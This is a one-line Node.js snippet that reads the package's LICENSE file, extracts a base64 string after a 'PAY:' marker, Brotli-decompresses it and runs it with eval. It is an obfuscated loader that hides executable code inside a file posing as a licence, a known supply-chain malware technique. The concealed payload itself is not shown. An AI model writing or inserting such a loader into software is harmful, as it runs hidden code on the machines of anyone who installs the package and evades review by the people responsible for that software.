eval(require('zlib').brotliDecompressSync(Buffer.from(require('fs').readFileSync(__dirname+'/LICENSE',
'utf8').split('PAY:')[1].split('\n')[0],'base64'))+'')